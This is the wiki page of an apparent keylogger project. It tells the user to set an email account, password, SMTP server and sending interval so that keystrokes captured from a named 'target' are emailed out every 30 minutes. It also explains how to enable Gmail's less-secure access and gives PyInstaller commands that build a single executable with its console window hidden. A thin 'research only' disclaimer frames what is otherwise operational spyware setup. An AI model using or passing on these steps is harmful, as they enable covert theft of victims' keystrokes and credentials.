Welcome to the keylogger-minhTNH wiki!


**DISCLAIMER**

This program is for research/learning purpose only. The author takes no responsibility for any one chooses to use the source files. By using this program, you accept that you are **agreeing to use the program at your own risk.**


**Some variables in the source you should notice:**

TO_EMAIL = 'youremail@gmail.com' #Change to your email

PS_EMAIL = 'yourpassword'        #Change to your password

PERIOD = 1800.0 #seconds         #The period between sending emails

TARGET_NAME = 'target 1'         #Name of a target

SVR_MAIL = 'smtp.gmail.com:587'  #Server mail. Here I use gmail


**Troubleshooting:**

- SMTPAuthenticationError when sending mail using gmail:

Sign in the gmail account that you use in the program, click the link below, and press the Turn On toggle button:
https://www.google.com/settings/security/lesssecureapps


**Creating the stand-alone executable:**

Run these command at the folder you store the source files
   >pip install pyinstaller

   >pyinstaller -w -F keylogger.py

-w: remove the opening of command prompt

-F: the executable is a single file

Now grab the exec file in the **dist** folder and enjoy it!

Thanks,
Minh Nguyen